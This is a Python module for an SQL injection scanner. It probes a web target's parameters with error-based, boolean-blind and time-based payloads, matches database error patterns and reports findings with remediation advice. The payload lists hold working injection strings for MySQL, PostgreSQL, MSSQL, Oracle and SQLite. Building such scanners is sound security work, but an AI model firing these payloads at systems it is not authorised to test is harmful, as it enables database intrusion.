"""
SQL Injection vulnerability scanner.

Implements error-based, blind boolean-based, and time-based detection techniques.
"""

import re
import time
from typing import List, Optional, Dict, Any
from loguru import logger
from src.scanners.base_scanner import (
    BaseScanner, ScanTarget, VulnerabilityResult,
    VulnerabilityType, Severity
)


class SQLInjectionScanner(BaseScanner):
    """
    Production SQL injection scanner with comprehensive detection.
    
    Detects:
    - Error-based SQL injection (MySQL, PostgreSQL, MSSQL, Oracle, SQLite)
    - Boolean-based blind SQL injection
    - Time-based blind SQL injection
    """
    
    vulnerability_type = VulnerabilityType.SQL_INJECTION
    
    # Database-specific error patterns
    ERROR_PATTERNS = {
        "mysql": [
            r"SQL syntax.*?MySQL",
            r"Warning.*?\Wmysqli?_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"check the manual that corresponds to your (MySQL|MariaDB) server version",
            r"MySqlClient\.",
            r"com\.mysql\.jdbc",
            r"Unclosed quotation mark after the character string",
            r"Query failed",
        ],
        "postgresql": [
            r"PostgreSQL.*?ERROR",
            r"Warning.*?\Wpg_",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"PG::SyntaxError:",
            r"org\.postgresql\.util\.PSQLException",
            r"ERROR:\s+syntax error at or near",
            r"ERROR: parser: parse error at or near",
            r"unterminated quoted string at or near",
        ],
        "mssql": [
            r"Driver.*? SQL[\-\_\ ]*Server",
            r"OLE DB.*? SQL Server",
            r"(\W|\A)SQL Server[^&lt;&quot;]+Driver",
            r"Warning.*?\W(mssql|sqlsrv)_",
            r"(\W|\A)SQL Server[^&lt;&quot;]+[0-9a-fA-F]{8}",
            r"System\.Data\.SqlClient\.SqlException",
            r"(?s)Exception.*?\WRoadhouse\.Cms\.",
            r"Microsoft SQL Native Client error '[0-9a-fA-F]{8}",
            r"ODBC SQL Server Driver",
            r"ODBC Driver.*? for SQL Server",
            r"SQLServer JDBC Driver",
            r"Unclosed quotation mark after the character string",
            r"'80040e14'",
            r"mssql_query\(\)",
        ],
        "oracle": [
            r"\bORA-\d{5}",
            r"Oracle error",
            r"Oracle.*?Driver",
            r"Warning.*?\W(oci|ora)_",
            r"quoted string not properly terminated",
            r"SQL command not properly ended",
            r"OracleException",
            r"oracle\.jdbc",
        ],
        "sqlite": [
            r"SQLite/JDBCDriver",
            r"SQLite\.Exception",
            r"System\.Data\.SQLite\.SQLiteException",
            r"Warning.*?\W(sqlite_|SQLite3::)",
            r"\[SQLITE_ERROR\]",
            r"SQLite error \d+:",
            r"sqlite3\.OperationalError:",
            r"SQLite3::SQLException",
            r"org\.sqlite\.JDBC",
            r"SQLiteException",
        ]
    }
    
    # Error-based payloads
    ERROR_PAYLOADS = [
        "'",
        "\"",
        "'--",
        "\"--",
        "')--",
        "\")--",
        "' OR '1",
        "\" OR \"1",
        "1' AND '1'='1",
        "1\" AND \"1\"=\"1",
        "' AND ''='",
        "\" AND \"\"=\"",
        "1' ORDER BY 1--",
        "1' ORDER BY 100--",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "1'; WAITFOR DELAY '0:0:0'--",
        "1'; SELECT SLEEP(0)--",
    ]
    
    # Time-based payloads by database
    TIME_PAYLOADS = {
        "mysql": [
            "' AND SLEEP({delay})--",
            "\" AND SLEEP({delay})--",
            "' OR SLEEP({delay})--",
            "\" OR SLEEP({delay})--",
            "1' AND (SELECT * FROM (SELECT(SLEEP({delay})))a)--",
            "'; SELECT BENCHMARK(10000000,SHA1('test'))--",
        ],
        "postgresql": [
            "'; SELECT pg_sleep({delay})--",
            "' AND pg_sleep({delay})--",
            "\" AND pg_sleep({delay})--",
            "'; SELECT CASE WHEN (1=1) THEN pg_sleep({delay}) ELSE pg_sleep(0) END--",
        ],
        "mssql": [
            "'; WAITFOR DELAY '0:0:{delay}'--",
            "' AND 1=(SELECT 1 FROM (SELECT SLEEP({delay}))a)--",
            "'; IF (1=1) WAITFOR DELAY '0:0:{delay}'--",
        ],
        "oracle": [
            "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',{delay})='a'--",
            "' AND SLEEP({delay})--",
        ],
        "generic": [
            "' AND SLEEP({delay})--",
            "' OR SLEEP({delay})--",
            "'; WAITFOR DELAY '0:0:{delay}'--",
        ]
    }
    
    # Boolean-based payloads
    BOOLEAN_PAYLOADS = [
        ("' AND '1'='1", "' AND '1'='2"),
        ("\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
        ("' AND 1=1--", "' AND 1=2--"),
        ("\" AND 1=1--", "\" AND 1=2--"),
        (" AND 1=1", " AND 1=2"),
        (" OR 1=1", " OR 1=2"),
        ("') AND ('1'='1", "') AND ('1'='2"),
        ("\") AND (\"1\"=\"1", "\") AND (\"1\"=\"2"),
    ]
    
    TIME_THRESHOLD = 4  # seconds
    
    async def scan(self, target: ScanTarget) -> List[VulnerabilityResult]:
        """Execute comprehensive SQL injection scan."""
        
        logger.info(f"SQL injection scan: {target.url}")
        
        results = []
        parameters = target.get_all_parameters()
        
        if not parameters:
            logger.debug("No parameters to test")
            return results
        
        # Detect database type first
        db_type = await self._detect_database(target)
        logger.debug(f"Detected database: {db_type}")
        
        for param in parameters:
            # Error-based detection
            result = await self._test_error_based(target, param)
            if result:
                results.append(result)
                continue
            
            # Boolean-based blind detection
            result = await self._test_boolean_based(target, param)
            if result:
                results.append(result)
                continue
            
            # Time-based blind detection
            result = await self._test_time_based(target, param, db_type)
            if result:
                results.append(result)
        
        logger.info(f"SQL injection scan complete: {len(results)} findings")
        return results
    
    async def _detect_database(self, target: ScanTarget) -> str:
        """Attempt to identify the database type from error messages."""
        
        if not target.parameters:
            return "generic"
        
        param = list(target.parameters.keys())[0]
        test_payloads = ["'", "\"", "'\"", "1'\""]
        
        for payload in test_payloads:
            response = await self.send_payload(target, param, payload)
            body = response.get("body", "")
            
            for db_type, patterns in self.ERROR_PATTERNS.items():
                for pattern in patterns:
                    if re.search(pattern, body, re.IGNORECASE):
                        return db_type
        
        return "generic"
    
    async def _test_error_based(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test for error-based SQL injection."""
        
        for payload in self.ERROR_PAYLOADS:
            response = await self.send_payload(
                target, param.name, f"{param.value}{payload}", param.location
            )
            
            body = response.get("body", "")
            
            for db_type, patterns in self.ERROR_PATTERNS.items():
                for pattern in patterns:
                    match = re.search(pattern, body, re.IGNORECASE)
                    if match:
                        return self.create_result(
                            target=target,
                            parameter=param.name,
                            payload=payload,
                            response=response,
                            severity=Severity.CRITICAL,
                            confidence=0.95,
                            title=f"Error-Based SQL Injection: {param.name}",
                            description=(
                                f"The parameter '{param.name}' is vulnerable to SQL injection. "
                                f"Database errors ({db_type}) are exposed in server responses, "
                                f"allowing extraction of data through error messages."
                            ),
                            indicator=f"Pattern matched: {pattern} ({db_type})",
                            remediation=(
                                "Use parameterized queries or prepared statements. "
                                "Never concatenate user input into SQL queries. "
                                "Disable verbose error messages in production."
                            ),
                            cvss_score=9.8,
                            cwe_id="CWE-89"
                        )
        
        return None
    
    async def _test_boolean_based(
        self,
        target: ScanTarget,
        param
    ) -> Optional[VulnerabilityResult]:
        """Test for boolean-based blind SQL injection."""
        
        # Get baseline response
        baseline = await self.send_payload(target, param.name, param.value, param.location)
        baseline_len = len(baseline.get("body", ""))
        baseline_status = baseline.get("status_code")
        
        if baseline_status == 0:
            return None
        
        for true_payload, false_payload in self.BOOLEAN_PAYLOADS:
            # Test TRUE condition
            true_response = await self.send_payload(
                target, param.name, f"{param.value}{true_payload}", param.location
            )
            true_len = len(true_response.get("body", ""))
            true_status = true_response.get("status_code")
            
            # Test FALSE condition
            false_response = await self.send_payload(
                target, param.name, f"{param.value}{false_payload}", param.location
            )
            false_len = len(false_response.get("body", ""))
            false_status = false_response.get("status_code")
            
            # Check for differential response
            true_similar_to_baseline = abs(true_len - baseline_len) < 100
            false_different_from_baseline = abs(false_len - baseline_len) > 100
            
            # Or check status codes
            status_differential = (
                true_status == baseline_status and 
                false_status != baseline_status
            )
            
            if (true_similar_to_baseline and false_different_from_baseline) or status_differential:
                # Verify finding
                verify_response = await self.send_payload(
                    target, param.name, f"{param.value}{true_payload}", param.location
                )
                verify_len = len(verify_response.get("body", ""))
                
                if abs(verify_len - true_len) < 50:
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=f"TRUE: {true_payload} | FALSE: {false_payload}",
                        response=true_response,
                        severity=Severity.HIGH,
                        confidence=0.85,
                        title=f"Boolean-Based Blind SQL Injection: {param.name}",
                        description=(
                            f"The parameter '{param.name}' is vulnerable to blind SQL injection. "
                            f"The server responds differently to TRUE vs FALSE SQL conditions, "
                            f"enabling extraction of database contents bit by bit."
                        ),
                        indicator=f"Response diff: TRUE={true_len} bytes, FALSE={false_len} bytes",
                        remediation=(
                            "Use parameterized queries or prepared statements. "
                            "Implement proper input validation."
                        ),
                        cvss_score=8.6,
                        cwe_id="CWE-89"
                    )
        
        return None
    
    async def _test_time_based(
        self,
        target: ScanTarget,
        param,
        db_type: str
    ) -> Optional[VulnerabilityResult]:
        """Test for time-based blind SQL injection."""
        
        # Get baseline response time
        baseline = await self.send_payload(target, param.name, param.value, param.location)
        baseline_time = baseline.get("elapsed_ms", 0) / 1000
        
        payloads = self.TIME_PAYLOADS.get(db_type, self.TIME_PAYLOADS["generic"])
        delay = self.TIME_THRESHOLD
        
        for payload_template in payloads:
            payload = payload_template.format(delay=delay)
            
            start = time.time()
            response = await self.send_payload(
                target, param.name, f"{param.value}{payload}", param.location
            )
            elapsed = time.time() - start
            
            if elapsed >= delay - 0.5:
                # Verify with second request
                start2 = time.time()
                await self.send_payload(
                    target, param.name, f"{param.value}{payload}", param.location
                )
                elapsed2 = time.time() - start2
                
                if elapsed2 >= delay - 0.5:
                    return self.create_result(
                        target=target,
                        parameter=param.name,
                        payload=payload,
                        response=response,
                        severity=Severity.HIGH,
                        confidence=0.90,
                        title=f"Time-Based Blind SQL Injection: {param.name}",
                        description=(
                            f"The parameter '{param.name}' is vulnerable to time-based blind SQL injection. "
                            f"SQL sleep commands cause measurable delays ({elapsed:.1f}s, {elapsed2:.1f}s), "
                            f"enabling extraction of database contents through timing analysis."
                        ),
                        indicator=f"Response delayed {elapsed:.2f}s (baseline: {baseline_time:.2f}s)",
                        remediation=(
                            "Use parameterized queries or prepared statements. "
                            "Implement query timeout limits."
                        ),
                        cvss_score=8.2,
                        cwe_id="CWE-89"
                    )
        
        return None
